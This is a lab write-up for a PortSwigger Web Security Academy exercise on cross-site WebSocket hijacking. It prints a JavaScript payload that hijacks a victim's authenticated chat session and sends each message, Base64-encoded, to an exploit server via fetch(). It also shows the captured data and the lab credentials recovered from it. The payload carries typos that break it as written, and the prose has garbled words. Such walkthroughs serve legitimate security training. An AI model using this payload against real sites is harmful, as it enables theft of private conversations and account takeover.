---
title: "Cross-Site WebSocket Hijacking | PortSwigger"
description: >-
  Cross-Site WebSocket Hijacking notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: plug
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Cross-Site WebSocket Hijacking

### Cross-site WebSocket Hijacking

{% embed URL="https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking/lab" %}

The app is an online store with a **live chat** feature implemented using **WebSockets**. /
Every time you visit the chat page, **the entire conversation history is automatically loaded**, without strict control of the origin of the query.

<figure><img src="../../.gitbook/assets/{94E83C7A-8139-4ADB-9792-CB0929065B1A}.png" alt=""><figcaption></figcaption></figure>

The messages exchanged use the following JSON format:

```json
{
    "user":"You",
    "content":"hi"
}
```

<figure><img src="../../.gitbook/assets/{94C75783-8DC8-4A12-8F33-DBDDBDF1AAC3}.png" alt=""><figcaption></figcaption></figure>

Exfil the history of the victim's cat through an attack of ** WebSocket hijacking intersite**, then use the recovered information to access his account.

***

#### Attack Principle

L的**Exploit Server** is used to host an HTML/JavaScript payload that:

1. Establishes a WebSocket connection to the target chat server.
2. Sends the required message to initialize the communication (`READY`).
3. Intercept all messages received via the WebSocket.
4. Exfil these messages to the Exploit Server after encoding in Base64.

***

#### Payload Used

A `data.js` file is created with the following content:

```javascript
<script>
var ws = new WebSocket("https://0aad0050046d2085eafd2fe700400041.web-security-academy.net/chat");
ws.onopen = functon() {
ws.send("READY");
};
ws.message = function(event) {
fetch("https://exploit-0ac70073043f200fea802ec601950065.exploit-server.net/?data=" + btoa(event.data));
};
</script>
```

This script runs in the victim's browser when she visits the Exploit Server and automatically runs its authenticated session.

<figure><img src="../../.gitbook/assets/{34FBE443-4C58-4F8A-87E7-D301BD0EF96D}.png" alt=""><figcaption></figcaption></figure>

#### Exfiled Data

The operating server receives several strings encoded in Base64, for example:

{% code overflow="wrap" %}
```bash
eyJ1c2VyIjoiSGFsIFBsaW5lIiwiY29udGVudCI6IkhlbGxvLCBob3cgY2FuIEkgaGVscD8ifQ==
eyJ1c2VyIjoiWW91IiwiY29udGVudCI6IkkgZm9yZ290IG15IHBhc3N3b3JkIn0=
eyJ1c2VyIjoiSGFsIFBsaW5lIiwiY29udGVudCI6Ik5vIHByb2JsZW0gY2FybG9zLCBpdCZhcG9zO3MgYmlqajlrNjFtOGJqdjE4dWc2N3UifQ==
eyJ1c2VyIjoiWW91IiwiY29udGVudCI6IlRoYW5rcywgSSBob3BlIHRoaXMgZG9lc24mYXBvczt0IGNvbWUgYmFjayB0byBiaXRlIG1lISJ9
eyJ1c2VyIjoiQ09OTkVDVEVEIiwiY29udGVudCI6Ii0tIE5vdyBjaGF0dGluZyB3aXRoIEhhbCBQbGluZSAtLSJ9
```
{% endcode %}

After decoding, the complete history of the cat is reconstituted:

```json
{"user":"Hal Pline","content":"Hello, how can I help?"}
{"user":"You","content":"I forgot my password"}
{"user":"Hal Pline","content":"No problem carlos, it&apos;s bijj9k61m8bjv18ug67u"}
{"user":"You","content":"Thanks, I hope this doesn&apos;t come back to bite me!"}
{"user":"CONNECTED","content":"-- Now chatting with Hal Pline --"}
```

#### Result

The sensitive information recovered allows identification of the victim's credentials:

* **User**: carlos
* **Password**: `bijj9k61m8bjv18ug67u`

These credentials can then be used to connect to Carlos' account and validate the lab.
